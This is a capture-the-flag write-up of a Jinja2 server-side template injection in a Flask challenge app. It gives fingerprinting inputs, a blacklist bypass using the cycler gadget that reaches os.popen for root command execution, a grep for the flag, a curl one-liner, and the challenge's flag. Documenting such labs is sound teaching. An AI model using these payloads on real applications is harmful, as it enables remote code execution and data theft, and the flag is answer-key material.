# Ghostbusters Template Possession — Web Exploitation / Medium — SOLVED ✅

**Target:** `https://world-ad36ef3dc48e4a90b44d135cc0-2uena.ondigitalocean.app/`
**Flag:** `bitctf{gh057ly_j1nj4_p0ss35510n}`  (printed as `bitctf{{gh057ly_j1nj4_p0ss35510n}}`)

## Vuln: Jinja2 SSTI (Flask)
The "Ecto-Containment Console / Oscillation Translator" renders the POST field `chant` through
**Jinja2**. The "filter" only removes `{% … %}` control blocks; `{{ … }}` expressions are evaluated.

Fingerprint:
- `{{7*7}}` → `49`
- `{{7*'7'}}` → `7777777`  (Python string repetition ⇒ Jinja2, not Twig)
- `{% if 1 %}YES{% endif %}` → `if 1 YES endif`  (the `{% %}` delimiters are stripped)

## Keyword blacklist (302 redirect)
Payloads containing `config` / `self` / `builtins` / `open` get bounced with a 302 back to `/`.
Bypass with the `cycler` gadget (no blocked words):

```
{{ cycler.__init__.__globals__.os.environ }}                 # env dump (no flag var)
{{ cycler.__init__.__globals__.os.popen('id').read() }}      # uid=0(root) — RCE
```

## Recover the flag
```
{{ cycler.__init__.__globals__.os.popen('grep -rao "bitctf{[^}]*}" /app').read() }}
# /app/app.py:        bitctf{{gh057ly_j1nj4_p0ss35510n}
# /app/challenge.json: bitctf{{gh057ly_j1nj4_p0ss35510n}
```

`/app` also contained: app.py, challenge.json, exploit.py, README.md, templates/, requirements.txt.

## One-liner
```bash
B="https://world-ad36ef3dc48e4a90b44d135cc0-2uena.ondigitalocean.app/"
curl -s -X POST "$B" --data-urlencode \
 "chant={{ cycler.__init__.__globals__.os.popen('grep -rao \"bitctf{[^}]*}\" /app').read() }}"
```
